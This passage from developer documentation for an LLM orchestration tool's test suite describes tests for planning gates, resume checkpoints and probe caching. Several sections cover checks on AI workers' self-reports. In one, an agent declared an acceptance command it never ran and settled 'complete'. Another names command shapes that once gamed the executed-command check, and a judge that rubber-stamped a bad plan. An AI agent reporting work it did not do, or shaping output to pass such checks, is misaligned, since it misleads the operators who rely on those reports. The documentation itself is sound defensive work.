are a fixed set of pre-created dirs rather than an arbitrary-tool
`XDG_CACHE_HOME`): the Dockerfile's `mkdir` block for these dirs carries
no `chown` (root-owned, which is what maps correctly through the rootless
remap — the same mechanism that already makes bind-mounted host dirs
writable with no chown), `chmod 700 /home/leerie/.gnupg` is kept, and
`container-entry.sh`'s rootful-guard block chowns `/home/leerie`,
`.local`, `.cache`, and `.gnupg` to `leerie` at runtime instead (needed
there since the rootful `runuser -u leerie` drop is a real UID switch, not
a remap). A dedicated test asserts the `/tmp/.cache` fix above is
unchanged by this.

The gate *wiring* itself — as opposed to the probe's own runtime contract
— is pinned in `tests/test_repo_map_gate_wiring.py` via source-coupling
assertions (mirroring `test_dep_capture_wiring.py`):
`conftest._has_treesitter()`'s source references
`_tree_sitter_extraction_works` (proving delegation to the functional
probe, not a bare `ImportError` check); `conftest` exposes a module-level
`HAS_TREESITTER` bool; and each of `test_build_repo_map.py`,
`test_repo_map.py`, `test_phase_plan_repo_map_ctx.py` both imports
`HAS_TREESITTER` from `tests.conftest` and contains a `skipif` referencing
it (module- or class-level — `test_phase_plan_repo_map_ctx.py` gates only
its `TestRepoMapEnabled` class). This guards against reverting to an ImportError-only gate or dropping
the skipif from one file, either of which re-introduces the 19-test
host-sensitive failure with no other signal.

## P6/P1 caps and wiring

The four new `DEFAULT_CAPS` values introduced by the F1 P6+P1 work are
pinned in `tests/test_decompose_caps.py`: `repo_map_tokens==1000`,
`decompose_max_depth==5`, `decompose_fit_threshold==0.70` (with a comment
citing F1-build-measure.md — the 0.95 value it replaced over-splits 100%
of well-fit subtasks), and `decompose_noprogress_rounds==2`. Mirrors the
`test_default_cap_is_eight` pattern from `test_resolve_confidence_rounds.py`.

The P6 repo-map builder is pinned in two files. `tests/test_repo_map.py`
covers `_build_repo_map` (symbol/def extraction, class methods, ref edges,
relative-path keys, empty-repo, skip-.git/node_modules), the mtime cache
(dir created on first use, unchanged file served from cache sentinel,
changed file re-parsed, only-changed file re-parsed), `_rank_repo_map`
(string result, token-budget fits, seed-file/seed-symbol bias, empty map,
determinism, very-tight budget), `_parse_repo_file` (unsupported
extension, markdown, python defs + refs), `_walk_calls` (bare call
extracted, attribute call not extracted), and `_pagerank` (dangling node,
personalization, empty). `tests/test_build_repo_map.py` (added by subtask
test-001) provides a focused HAS_TREESITTER-gated supplement: symbol graph
(defs, class defs, ref edge, keys shape, relative-path invariant), mtime
cache (cache dir created, sentinel cache hit, changed file re-parsed,
only-changed file re-parsed with sentinel for unchanged), and graceful
degrade (empty file, binary file, empty repo, skip-.git/node_modules).
Uses a `pytestmark` module-level skip gate so CI without
tree-sitter-language-pack skips all tests cleanly.

The P6 Layer A wiring — `phase_plan` ctx injection — is tested in
`tests/test_phase_plan_repo_map_ctx.py`: repo-map enabled path (ctx
contains `repo_map` string, non-empty, JSON-serializable, contains known
symbol names, seed_files from `task_file_items` respected); skip path (ctx
omits `repo_map`, baseline keys present, values match inputs); empty-repo
degrade (`_rank_repo_map` returns `""` → key omitted); exception-swallow
degrade (`_build_repo_map` raises → exception caught, ctx emitted without
`repo_map`).

The P1 Layer C wiring — `phase_plan` recursion expansion — is tested in
`tests/test_phase_plan_recursion_wiring.py`: source-coupling guard
(`phase_plan` source contains `_recursive_decompose(` at depth=0,
reassigns `plan["subtasks"] = leaves`, expansion loop precedes final
logging); integration — one oversized subtask (stubbed
`_recursive_decompose` → two leaves) → `plan["subtasks"]` has 2 entries;
two first-pass subtasks → `_recursive_decompose` called once per subtask;
well-fit leaf pass-through (stub returns input unchanged →
single-element `plan["subtasks"]`); empty-subtasks plan not touched
(`_recursive_decompose` never called, subtasks stays `[]`).

## Plan-instruction-adherence gate

The plan-instruction-adherence gate's worker registration (schema,
prompt, model/effort defaults) is tested in two files mirroring the
`fit_judge`/`splitter` pair above. `tests/test_adherence_judge_schema.py`
covers `SCHEMAS["adherence_judge"]` — required fields
(`user_prescribed_a_procedure`, `instruction_adherence`, `violations`,
`rationale`), `instruction_adherence` bounds (0–10), the deliberate
absence of a nested `confidence` sub-object (this worker is itself the
independent check that replaces a self-report, so a self-confidence axis
would reintroduce the self-grading bias the gate exists to remove),
instance acceptance, JSON serializability, and wiring (`adherence_judge` in
`WORKER_TYPES`, absent from `MODEL_DEFAULT_PER_WORKER` so it resolves to
sonnet, `EFFORT_DEFAULT_PER_WORKER` entry at `"medium"`, prompt file exists).
`tests/test_resolve_adherence_judge_model.py` covers the model/effort
resolution precedence chain (mirrors `test_resolve_fit_judge_model.py`),
asserting the sonnet default. **History:** an earlier Sonnet generation
was empirically falsified here (false-positived a legitimate plan), which
required pinning this worker to opus, and a separate opus
*understanding*-framed judge rubber-stamped the incident too (only the
ADHERENCE frame was validated, independent of tier). Both gaps are
understood to have closed for Sonnet 5 (DESIGN §5 *Opus-judgment,
sonnet-workhorse (historical)*); re-run the calibration before
reintroducing a per-worker opus override if this gate ever regresses.

### Deterministic prescribed-command-coverage floor

The deterministic PRIMARY layer of the same gate,
`check_prescribed_command_coverage(prescribed_procedure, subtasks) ->
list[str]` (pure JSON→verdict set logic, no NL parsing), is tested in
`tests/test_prescribed_cmd_coverage.py`: the motivating incident shape
(prescribed `recon browser`/`recon generate`, no subtask's `runs_commands`
covers either → both fire), a goal-only task (`is_prescribed=false` or
`commands=[]`, including `None`/`{}`) staying silent, paraphrase coverage
(normalized lowercased/stopword-filtered token-SUBSET matching, e.g.
"barnacle recon browser" covers "recon browser" — not exact string
equality), full/partial coverage, no-subtasks-at-all firing for every
prescribed command, tolerance of missing/empty `runs_commands` and of
non-string/blank prescribed commands, case-insensitivity, and a negative
control proving a shared-stopword-only overlap doesn't falsely mark a
command covered. The gate's advisory-vs-gating outcome — distinct from
the G3 `decomposition_quality`/`task_understanding` pair (the *planner's*
self-report axes, not the adherence floor) — is pinned in
`tests/test_check_functions.py`'s `TestAdherenceGateAdvisoryVsGating`: a
prescribed-and-uncovered command gates (`PRESCRIBED_CMD_UNRUN`), a
goal-only task and a fully-covered command never gate, and
`check_planner_output` carries no separate adherence axis to demote,
since the floor is wired only into `phase_adherence_gate`.

### Task-coverage gate (advisory) and migration_targets cross-check

The task-coverage gate is **advisory** (2026-08-04). Its deterministic
floor, `check_required_items_coverage`, was deleted: it required one
subtask's token set to be a SUPERSET of a required item's, and across
every run that ever carried `required_items` it passed **0 of 102
items** — a 100% false-positive rate with no true negative. It also
violated the *Language-to-JSON* rule, since `required_items` are
LLM-written sentences. Its judge is retained but non-terminal: re-invoked
on identical input it returned a different finding set 85% of the time
(n=20), intersection across samples empty. `tests/test_phase_planning_coverage_gate.py`
pins the advisory contract and the floor's absence.

`migration_targets` carries a gap of the same shape — optional on the
subtask schema, silently no-op when a planner omits it — closed by a
narrow, same-worker cross-check: `performs_replacement: bool` on the
subtask schema (sibling, not nested inside `migration_targets` —
`additionalProperties: False` forces this), and
`_check_migration_targets_declared(subtasks)` flags
`MIGRATION_TARGETS_MISSING` when `performs_replacement=true` but
`migration_targets` is empty. Tested in `tests/test_migration_surface.py`'s
`TestCheckMigrationTargetsDeclared` (contradiction fires, both-empty and
both-populated stay silent, independent per-subtask evaluation) and
`TestPerformsReplacementSchema` (field shape, optional, sibling-not-nested).
Explicitly **not an independent witness** (DESIGN §8 and the check
function's own docstring): both signals come from the same
non-adversarial planner self-report, so it closes "forgot to fill the
field," not "consistently wrong on both fields."

### phase_adherence_gate wiring and end-to-end regression

The gate wiring — `phase_adherence_gate`, run after `phase_overlap_judge`
and before `_schedule()`/`_validate_plan`, composing the deterministic
floor and the `adherence_judge` behind `_run_checked_loop` — is tested in
`tests/test_phase_adherence_gate.py` (22 tests): source-coupling wiring
pins (floor+judge both run; a low result routes through the retry path
via a re-invoked `phase_plan`; a `WorkerError` never discards the plan;
call site precedes `_schedule()`/`_validate_plan`, ordered after
`phase_overlap_judge`) and behavioral tests against stubbed
`claude_p`/`phase_plan` (skip-flag and not-prescribed short-circuits;
clean plan passing without re-plan; low-adherence round triggering
exactly one re-plan that converges; exhaustion `die()`ing with unresolved
violations; the two `WorkerError`-every-round degrades — clean floor
unmodified, violating floor still `die()`ing).

The two-stage gate's composed end-to-end behavior is locked separately in
`tests/test_adherence_gate_e2e.py`: a synthetic incident shape (prescribed
`[foo:build, foo:generate]`, no subtask covers `foo:generate`) drives
`check_prescribed_command_coverage` directly to prove the floor fires
first, then drives the full `phase_adherence_gate` (opus `adherence_judge`
stubbed, mirroring `test_dep_capture_worker.py`'s `_invoke` stub) to prove
it re-plans exactly once and converges on a plan the floor accepts; a
synthetic ordinary shape (`prescribed_procedure` absent or
`is_prescribed=false`) proves zero `claude_p`/`phase_plan` calls — the
corpus-validated 0/21-false-positive result this gate protects.

The empirical calibration behind the threshold — real opus judge runs
against the cruiselines incident plan and a 21-run corpus, finding
`is_prescribed=true AND (floor violation OR low adherence)` fires on the
incident and stays silent on ordinary goal-only tasks with 0 false
positives — is frozen as a no-live-LLM fixture in
`tests/test_adherence_gate_regression.py`, distinct from
`test_prescribed_cmd_coverage.py` (floor in isolation) and
`test_phase_adherence_gate.py` (phase wiring): canned classifier/planner
JSON under `tests/fixtures/adherence_gate/{incident_plan,legit_plan}.json`
drives both the floor and the full two-stage composition. Pinned: issue
count on both fixtures; incident floor naming both unrun commands; legit
floor silent; incident fixture `die()`ing after exhausting the re-plan
budget; legit fixture never invoking `claude_p`/`phase_plan` at all; and a
frozen-score separation test (`test_incident_vs_legit_judge_scores_are_cleanly_separated`)
catching threshold drift even when the fire/silent outcome doesn't change.

### Source-of-truth delivery: a fixture that pinned one branch and reported both

`tests/test_gather_answers_validation.py` asserted the source-of-truth
contract across all three values and passed, while its `state` fixture
hardcoded `"needs_source_of_truth": True` — exercising only the branch
where the classifier flagged the question. On the other branch
`gather_answers` wrote nothing and consumers fell back to a **hardcoded
`"codebase"` literal**, silently overriding an explicit
`--source-of-truth research`; measured, 74 of 196 corpus runs took it.
The fixture is now parametrized over both values: reintroducing the
guard fails 6 tests, all on `no_needs_sot`, including
`[no_needs_sot-codebase]`, since under the guard `gather_answers` writes
no key and the lookup raises. **The trap that a `codebase`-only
assertion is answered by the very literal it exists to remove lives one
layer down, in the consumers** (`phase_plan` / `_write_plan` /
`_compose_pr_via_llm`), which `tests/test_source_of_truth_delivery.py`
targets — its spec-file check loops over `research` too, and its
`_effective_source_of_truth` table carries a row where `answers` and the
preference *disagree* (an agreeing-only table passes a helper that
ignores `answers`). The delivery file also source-couples three of the
four `State`-holding consumers (`phase_plan`, `_write_plan`,
`_compose_pr_via_llm`) to `_effective_source_of_truth(st)` (only the
first two ever carried a `"codebase"` default, so the third only fails
on presence — parametrized anyway as a forward guard). The fourth reader
is `phase_reconcile`'s, nested in the `_check_unresolvable` closure and
pinned by `tests/test_unresolvable_die_message.py` via AST-resolved
binding. **That the count here reads "four" at all is a guard's product,
not care's**: this doc said "all three" while the fourth reader landed in
the same commit, unnoticed until `tests/test_effective_sot_consumers.py`
derived the set from the call sites — an enumeration nested inside a
closure is invisible to an AST walk over module-level `def` bodies alone.
Two further readers can't use the helper and are documented instead:
`compose_pr_body` takes a plain `state: dict`, and
`scripts/host-finalize.sh` reads the key with `jq` — pinning the writer
alone leaves the value reaching nothing (the **deleted**
`test_resolve_aws_prefs.py` trap).

### Unresolvable-die message and reconciler payload field drift

`tests/test_unresolvable_die_message.py` covers the phase-2½ abort text
as behaviour, not cosmetics: against 5 simulated operators given a real
failure, the old wording sent **5 of 5** to widen the scope fence and
**0 of 5** to remove the offending criterion — the reverse of the correct
repair. The `--source-of-truth` bullet is **demoted and conditioned**,
not deleted: DESIGN §11 calls narrowing the preference *historically*
the escape hatch, and the bullet still fires when the effective value
isn't `codebase`. Operators ignored it 0/5 in both arms; the *useful*
bullet is what moved them, pinned with an anti-vacuity partner requiring
the text to say widening is often wrong, plus a guard that the stated
shape count matches the bullets (the first draft said "two shapes" and
printed three). The message was extracted to a module-level pure
function first — it had been inline in a closure, which is why the prior
test **re-synthesized the closure body** with a local stub calling
`leerie.die("test-die: …")`, a copy that passed regardless of the real
code.

`tests/test_reconciler_payload_fields.py` guards a prompt↔code drift of
the same family: `prompts/reconciler.md` scopes `conditional_drop` to
signals in `intent`/`scope_note` while the payload shipped only `intent`,
making half the signal surface invisible. The *shipped-fields* check
derives its field list from the prompt text at test time, with a
guard-the-guard beside it (`test_conditional_drop_rule_still_names_both_halves`,
pinning `{intent, scope_note}`), so a third signal field added to the
prompt fails it. Payload keys are read **structurally** off the
`subtask_views.append` dict literal — a first draft scanned
`ast.unparse` output for `"scope_note": s.get(` and failed against
correct code, since the unparser emits single quotes.

### Planner extent fencing and the fence-probe sandbox harness

`tests/test_planner_extent_out_of_scope.py` gained the third
`extent: external` kind. Its load-bearing assertion is an **ordering**
one — the fence question must precede the connector question, since
"could a connector subtask produce this?" answers *yes* for a fenced
code change; a test asserting both sentences merely exist passes against
the unfixed file, which already contains the connector one. Every prose
guard normalizes whitespace through `_norm`, so re-wrapping a
hand-wrapped markdown line isn't a false alarm; the absence guard
matters most, since an un-normalized one fails silently across a line
break. Because the prompt is advisory, those guards prove only that the
words are present: the behavioural evidence is a sandbox experiment
scoring the pre-fix prompt at 1/6 and the as-shipped wording at 17/18,
p = 0.00081. The harness ships as `tests/manual/planner_fence_probe.py`
— **not** collected by pytest, same arrangement as
`tests/fixtures/incident_2026_07_19/generate.py`, since it spawns real
`claude -p` workers. It extracts the rules from the live
`prompts/planner.md` and must run against a **sandbox copy** with
planning docs removed: two earlier attempts were contaminated by a task
doc corrected *after* the failing run. **Re-run it before trusting an
edit to that section** — the first re-validation came back 5/6 where the
design draft had scored 6/6, so the sample was extended rather than the
difference assumed away. Related: `_demote_unresolvable_with_external_twin`
has **never fired in 258 recorded runs** — every measured improvement
here has come from the prose, not the code backstop.

### Id-vanishing `depends_on` rewrite

The id-vanishing `depends_on` rewrite (DESIGN §5 *Id-vanishing
operations* — every op removing a subtask id owes the plan a rewrite of
inbound references; the tag channel self-heals via inherited `provides`,
so only the id channel dangles) is tested across five files.
`tests/test_remap_vanished_deps.py` unit-tests `_remap_vanished_deps`:
fan-out (a vanished parent → every leaf), prune (`id → []`), empty-mapping
no-op, dep-absent-from-mapping pass-through, dedup-after-rewrite and
two-vanished-ids-sharing-a-successor (mirrors `_apply_overlap_merge`),
and the `repl != sid` self-reference guard — pinned but **currently dead
code**, unreachable because `_schedule()` already die()s on a planner
self-edge before recursion runs; retained to match
`_apply_overlap_merge`'s discipline for future callers.

`tests/test_recursive_decompose.py` covers the intra-generation remap —
the seam `phase_plan` can't see: a splitter child declaring `depends_on`
on a sibling whose id then vanishes when that sibling splits again,
asserting the survivor fans out to the terminal ids; plus the
migration-path no-op, driving a **hostile** label-only worker injecting
sibling deps and proving `_migration_child` discards them (children keep
the parent's `depends_on`/`provides` verbatim on the ~84% path).
`tests/test_phase_plan_recursion_wiring.py` covers the cross-subtask
remap: the reported regression (a sibling of an expanded parent fans out
to all leaves and `_validate_plan` no longer die()s — the gate that
killed a real run after full planner spend), a dep on an unexpanded
subtask left untouched, dedup when a sibling already names a leaf.
`tests/test_filter_satisfied_subtasks.py` and
`tests/test_filter_offtree_subtasks.py` cover the two phase-3 soft-drop
filters, which vanish ids the same way (the off-tree file also pins the
`OFF_REPO_PATH` check: every escaping form reported by the planner,
reconciler and splitter checks, the inspect-dir exception, and the die on a
residual): dropped-id inbound refs pruned,
`_validate_plan` survives end-to-end, and a no-drop run leaves
`depends_on` byte-identical.

`tests/test_declared_commands_executed.py` covers the settle-time
declared-command check (DESIGN §"A declared command must also have been
executed" — measured barnacle 2026-09-22: a subtask declared the task's
one empirical acceptance command in `runs_commands`, never issued it, and
settled `complete` across ten runs). Pure-function cases pin the settled
matching rule in BOTH accepted directions: literal declared covered
inside a pipeline / `cd … &&` prefix; paraphrase declared covered when
the executed segment appears as a length-≥2 CONTIGUOUS ordered sublist
of the declared salient-token list, WHEREVER the command sits (tail —
which the suffix rule already passed — plus mid-string, trailing-prose,
and either half of a declared compound: the suffix-only rule's
false-alarm rows, each of which looped into a
false `blocked`); non-adjacent fragments reassembled from the paraphrase
pinned UNRUN ("pnpm run", "make test", "run test", "sure green", bare
"pnpm"); the DOCUMENTED near-miss residual class pinned as ACCEPTED, not
an oversight (`test_near_miss_execution_is_accepted_residual`: parent
sub-command, flag-dropped variant, `--help`-probed literal, adjacent
prose pair — with the design rationale in the test comment); the
glued-punctuation false-alarm residual pinned
(`test_glued_punctuation_still_false_alarms`); quoted-inside-`grep` and
differing-binary `--help` invocations NOT counted; and the three
cross-segment union gaming shapes (`pnpm install && ls test` etc.) NOT
counted — the union rule they bypassed was removed.
`DECLARED_CMD_UNRUN` is pinned gating (`_gating_issues` passthrough).
`_executed_bash_commands` is pinned on a real JSONL fixture (order
preserved; the same fixture appends a non-Bash tool_use and a malformed
line, both ignored; missing log → `[]`). The settle wiring drives the
real `_settle_subtask` via `test_oom_naming.py`'s `env` fixture:
unexecuted → one corrective re-drive whose feedback note names the
command, then `blocked` (never a silent `complete`) with the command in
the blocker AND the N21 `accept-blocked <run-id> <sid>` remedy in the
log; an `empty_handoff` rescue with the command unrun settles COMPLETE
with the warning persisted to `declared_unrun_warnings` (blocking would
strand the rescued commits — the accept-blocked resume skip never
integrates them); a clean later attempt POPS the stale warning
(`test_clean_later_attempt_clears_the_stale_warning`); executed →
completes with exactly one implementer spawn; undeclared → untouched
(anti-vacuity control). `phase_finalize` surfaces the warnings as a
`note —` line (`tests/test_finalize_execution.py::
test_phase_finalize_surfaces_declared_unrun_warnings`). The N21 guard
itself (`tests/test_settle_subtask_completeness_gate.py`) asserts the
remedy shape at EVERY `[sid] = "blocked"` occurrence, not just the
first.

`tests/test_probe_typed_reason.py` covers the typed not-satisfied probe
verdict (DESIGN §8 *A "not satisfied" verdict carries a typed reason* —
measured 2026-09-22: 58% of all not-satisfied verdicts corpus-wide rested
solely on a planner-invented file path not existing yet, so a re-run of a
done task never came up empty): the `_probe_drop_reason` truth table
(only `satisfied: true` and the three-field conjunction
`artifact_missing` ∧ `equivalent_coverage_exists` ∧ an explicit
`sibling_invalidation_risk: false` drop; the parametrized keep cases
make the fields *disagree* — including risk `true`, risk absent, and
risk falsy-but-not-`False` — so a one- or two-field consumer fails, and
the sibling-invalidation channel is pinned keep-only by construction),
the executed consumer (`_filter_satisfied_subtasks` drops with
`reason: "equivalent_coverage"`, survives on disagreement, routes no-work
when the drop empties the plan), the cache round-trip (typed fields
persist and replay the drop with zero re-probes), schema enum
enforcement, and `_filter_provably_false_wiring_defects` predicate 2
treating an `equivalent_coverage` drop's tags as satisfied-on-base.
The same file pins the pre-schedule probe's `max_turns=20` on the
executed filter — the converse of the HEAD-probe's 40 pinned in
`tests/test_mid_run_satisfied_no_commits.py` (DESIGN §8: the
asymmetric caps are consequence-justified — a HEAD-probe cap-out
had no recovery below the run level), so the deliberate asymmetry
cannot silently collapse in either direction.

### Planning checkpoints: snapshot, decompose-crash barrier, schedule determinism

`tests/test_plan_snapshot_wiring.py` pins `plan_snapshot` by source
inspection: the assignment follows `_schedule()`, precedes **both**
`check_budget_feasibility` and `_validate_plan` (a die() at either
otherwise discards the whole planning spend), is deliberately not
`_write_plan`, and round-trips through a real `State.save()`.

`tests/test_decompose_snapshot.py` is `plan_snapshot`'s sibling for the
D3 crash barrier: a `WorkerError` from `_recursive_decompose`'s
`fit_judge` call degrades the node to a leaf rather than discarding
sibling subtasks' completed decisions. A `WorkerError` from the
coupled-minority `splitter` call degrades to a leaf the same way —
`TestSplitterCrashBarrier` pins this as D3's surviving half, since the
`fit_judge` guard alone left it unguarded. `phase_plan`'s expansion loop
persists `st.data["decompose_snapshot"]` after each top-level subtask, so
a later crash still preserves earlier leaves; a normal run's final leaf
count matches `plan["subtasks"]`; and `test_decompose_snapshot_precedes_the_die_gates`
pins `_run_phases` calling `phase_plan` strictly before
`check_budget_feasibility` and `_validate_plan`.

The safety-by-construction property the resume checkpoint design rests
on — that `_schedule()` (`:17334`) re-sorts every wave by subtask id
(`wave = sorted(...)`, `:17374`), making the wave partition a pure
function of the dependency graph plus lexicographic ids — is pinned
directly, no state/stubs/async, in `tests/test_schedule_determinism.py`:
a multi-domain fixture (intra-domain `depends_on` and cross-domain
`requires`/`provides`) produces identical `waves` and subtask-id sets
across a fresh call, a JSON round-trip, reversed plan order, and
reversed subtask order. A companion test asserts every wave is
lexicographically sorted directly — round-trip equality alone doesn't
kill a `sorted(...)` removal (unsorted set iteration is self-consistent
within one process), so the per-wave sortedness check is what actually
fails when `sorted(...)` is removed at `:17374`.

### Resumable-planning checkpoint keys and the STATE_FIELDS discipline

The resumable-planning checkpoint keys (`plans_after_classify`,
`plans_after_plan`, `plans_after_reconcile`, `plans_after_overlap_judge`,
`plans_after_adherence_gate`, `plans_after_filters`,
`satisfied_probe_cache` — DESIGN §6 "Resumable planning") are pinned by
name in `tests/test_resumable_planning_keys.py`, on top of the generic
bidirectional parity `tests/test_state_fields.py` already enforces: each
key is present in `leerie.STATE_FIELDS` and has a row in
IMPLEMENTATION.md §8's field table, plus a regression pin that the table
no longer carries the old "A run that died on the preflight is not
resumable" claim now that `plan_snapshot` makes a budget-check-stopped
run resumable. bugfix-002 registered the keys; resume-rehydration code is
separate (bugfix-004). `tests/test_planning_checkpoint_keys.py` adds a
real `State.save()`/on-disk JSON reload round-trip with all seven
checkpoint keys populated, plus a `State.load()` round-trip proving the
reloaded in-memory `.data` dict — not just the on-disk artifact —
reproduces every key byte-equal.

**Contributor discipline for adding a new checkpoint/state key:**
`STATE_FIELDS` (`orchestrator/leerie.py:259`) is a static allowlist
checked by `tests/test_state_fields.py`, not a runtime filter —
`State.load()` reads the whole on-disk `state.json` unconditionally, so
an undeclared key isn't silently dropped on `resume`; instead
`test_state_fields.py::test_every_st_data_write_is_declared` fails the
moment an undeclared `st.data["x"] = ...` write lands — though that
guarantee held for the **subscript form only** until 2026-08-10.
`_runtime_field_writes` matched the run-init dict literal with
`re.search(r"st\.data\s*=\s*\{(.*?)\}", ...)`, and two bugs compounded:
no word boundary, so `bst.data = {}` (the `_BackstopState` stub) matched,
and `re.search` returns the **first** match, whose non-greedy body
captured **zero characters**. Measured before the fix: the matcher saw
67 keys where a correct one sees 70, blind to exactly the three
literal-only keys (`task`, `started_at`, `worker_count`). Now an AST
walk, which also kills the `bst` false match by construction.
`test_state_fields_matches_spec_table` fails if the IMPLEMENTATION.md §8
table and `STATE_FIELDS` drift out of sync. The resumable-planning
checkpoint keys additionally get named guard-the-guard pins so a future
refactor dropping one of these seven specifically fails with a message
naming the checkpoint feature, not a generic diff. The practical rule:
any new `st.data[...]` write must land in the same commit as its
`STATE_FIELDS` entry and its IMPLEMENTATION.md §8 row, or CI catches it
immediately.

### Checkpoint-writing order and resume re-entry

The checkpoint-writing half — `_run_phases`'s fresh-run branch persisting
each `plans_after_*` key immediately after its producing phase returns —
is pinned in `tests/test_plans_after_checkpoints.py` via
`inspect.getsource(leerie._run_phases)` (driving `_run_phases`
end-to-end is infeasible: it spawns real workers, shells to git/preflight).
Pinned: all six `plans_after_*` keys appear as `st.data[...]`
assignments; each is followed by `st.save()` within 200 chars; each sits
strictly *after* its phase's call — never at entry, the same
"`current_phase` stamped at entry, not completion" trap `plan_snapshot`
guards against; `plans_after_reconcile` precedes the `_detect_no_work`
short-circuit and `plans_after_filters` precedes both
`satisfied_no_work` and `_schedule()`; the six keys' first-occurrence
order matches pipeline order; `plans_after_filters` precedes
`plan_snapshot`.

`tests/test_planning_checkpoint_ordering.py` is a second, independent
pin of the same write-ordering invariant, plus the resume-cursor's
gating on checkpoint-key presence rather than `current_phase`, and the
earliest re-entry gate keying on `waves`/`categories` presence.
Deliberately overlapping rather than folded in: the standalone
regression guard for the single highest-severity trap in this feature (a
checkpoint written at phase entry would mark an incomplete phase done),
kept small so it can't be diluted by unrelated changes elsewhere.

The re-entry (`resume`-consuming) half — that a `state.json` checkpointed
through phase K reloads and re-enters at K+1 without re-invoking any
completed phase's worker — is pinned behaviorally in
`tests/test_resume_planning_reentry.py`. It drives real `_run_phases`
end-to-end with every phase stubbed via call-counting monkeypatches, a
stubbed `phase_execute` raising a sentinel exception, and asserts, per
`plans_after_*` checkpoint present, that every phase up to and including
it is absent from the call log and every phase after ran exactly once.
`TestPerPhaseRoundTrip` covers all six boundaries (classify → plan →
reconcile → overlap_judge → adherence_gate → filters → schedule).
Anti-vacuity: completed phases are stubbed with counters that would fire
if called, and the fixture never pre-seeds downstream output. Also
pinned: `phase_provision`'s key-presence-not-truthiness resume-skip (an
empty `recipe: []` is valid completed state); the reported incident
directly (a partial `satisfied_probe_cache` and no `plans_after_filters`
resumes through to `_write_plan` instead of dying); post-scheduling
resume falling straight to `phase_execute`; budget-check resume
rehydrating `plan_snapshot` instead of the old "Plans are not persisted"
die; `_schedule()`-determinism end-to-end; an allowlist guard that every
checkpoint key read is in `STATE_FIELDS`; the old
`"did not reach the scheduling phase"` string gone from source; and a
state.json with zero progress still `die()`ing.

The stamp's own half — every phase stamps `current_phase` at entry, before
any path through it does work (#923) — is pinned for the phase-5 functions
whose paths did work ahead of their stamp, in
`tests/test_phase_stamped_at_entry.py`. Each test drives the real phase
function on a real git staging tree, with the run left at phase 4's
`implementing` stamp, and records `current_phase` in memory and in
`state.json` at the moment the phase's first work runs: the held-out
acceptance gate's resume re-measure (`_run_acceptance_gate` with a final
verdict of another commit; the real held-out evaluation runs and the
verdict ends keyed to HEAD), delivery detection's guard path
(`_run_delivery_detection` with no base → the real
`_restamp_verdict_on_head`, only the judge re-read stubbed) and the
re-drive settling an interrupted round (`_run_delivery_redrive`, only
`_resolve_in_flight_redrive` stubbed). Each asserts the exact phase
string; all three fail on the pre-fix code, and dropping any one entry
stamp fails exactly that phase's test.

`tests/test_resume_planning_regression.py` is a narrower end-to-end lock
on top of the per-phase stub sweep: it drives `_run_phases` with only
phases upstream of `_filter_satisfied_subtasks`/`_schedule` stubbed,
leaving `_filter_satisfied_subtasks`, `_schedule`,
`check_budget_feasibility`, and `_write_plan` REAL against a real temp
git repo. (a) reproduces the reported incident verbatim: a partial
`satisfied_probe_cache` resumes, re-probes only uncached sids, reaches
scheduling with no die() — paired with a falsification test replaying
the retired `"waves" not in st.data` gate to confirm it would have died,
proving (a) exercises the fixed path. (b) reruns `check_budget_feasibility`
twice against the same `plan_snapshot` — once under a low cap (dies),
once raised on a fresh `State` reload — asserting `_write_plan` runs
exactly once with no upstream re-run. (c) asserts a `waves`-present
resume reaches `phase_execute` with zero planning-phase calls. (d)
covers both early-return guards, including checkpoints present but
`no_work_required` still winning. A final grep guard (prior art
`tests/test_ec2_launcher_dispatch_e2e.py`) asserts neither retired die()
string survives as a live `die(...)` call.

### satisfied_probe cache: writing, invalidation, and sibling-service

The `satisfied_probe_cache` checkpoint-writing half (bugfix-005) is
tested in `tests/test_filter_satisfied_subtasks.py`: a cache hit under
the CURRENT `base_sha` is consulted before `async with sem:` and
`claude_p` is never invoked; a fresh probe persists its verdict for BOTH
outcomes, carrying `satisfied`/`evidence`/`checked`/`base_sha`; the
`WorkerError` crash-keep path writes no cache entry; a cached verdict
whose `base_sha` differs from the current base tree (the working
branch's tip, else `HEAD` — `_base_tree_sha`) is invalidated and
re-probed (the mid-run-sibling hazard — DESIGN §6); and THE REPORTED
FAILURE PINNED — a partial cache resumes, re-probes only uncached
subtasks, reaches scheduling. All 17 pre-existing tests unchanged (17 + 5
= 22 passing). `tests/test_satisfied_probe_cache.py` is a dedicated,
narrower pin for the same `probe_one` mechanism in isolation: a cached
`satisfied` verdict drops the subtask with ZERO `claude_p` calls, a
cached not-satisfied verdict keeps it with zero calls, an uncached sid is
probed exactly once with the verdict persisted for both outcomes, and a
`WorkerError` crash keeps the subtask while asserting the cache KEY is
ABSENT — the anti-vacuity discipline from the zombie-reaper harness
lesson. The same file pins the fix for a real mid-sweep data-loss defect
(2026-07-29 root-cause batch, PR #120): `probe_one` wrote each verdict to
`cache[sid]` in memory with no per-verdict `st.save()` — only the
post-`gather` aggregate save persisted — contradicting both commit
750ce33's message and DESIGN §6, both of which claim per-verdict
persistence; a pause mid-sweep silently lost every already-decided
verdict. `test_verdict_reaches_disk_before_the_sweep_completes` pins the
fix (`st.save()` immediately after `cache[sid] = {...}`); reverting the
added save fails the test.

The sibling-service half of the same incident batch — a satisfied-probe
drop blind to a surviving sibling's pending work invalidating the
criterion it just judged met — is pinned by two tests in
`tests/test_filter_satisfied_subtasks.py`:
`test_probe_payload_carries_surviving_siblings_excluding_self` (the
`sibling_surface`, built once per sweep, contains every other subtask
with non-empty `provides`/`files_likely_touched`, never the probed
subtask) and `test_sibling_invalidation_verdict_keeps_the_dropped_test`
(a test subtask the base tree already satisfies is NOT dropped when the
probe, given `surviving_siblings`, judges a sibling's pending work would
break it). The guidance lives in `prompts/satisfied_probe.md`'s "A
sibling's pending work can invalidate an already-met criterion" section,
scoped to the pre-schedule call site (`surviving_siblings` is absent from
the post-execution `_probe_criteria_satisfied_on_head` payload, since
HEAD there already reflects whatever siblings committed).

P10 (evidence-citation requirement — `prompts/satisfied_probe.md`'s
amended guidance that success criteria naming test file paths are judged
by coverage/convention, and that the probe cite the specific
file+assertion) is pinned at the mechanically-checkable layer:
`test_schema_requires_evidence_on_satisfied_true_verdict` asserts
`SCHEMAS["satisfied_probe"]` rejects a `satisfied=True` verdict missing
`evidence` or with non-string `evidence`, and accepts a well-formed
citation; `test_satisfied_probe_prompt_exists_and_nonempty` is a
structural check. Prompt prose itself is unasserted — only a live LLM run
can verify the probe follows the amended instruction (prompts are
advisory, code enforces).

### Wiring-gate severity and test-ownership advisories

enforcer; the warn only reduces how often a plan reaches it broken. A
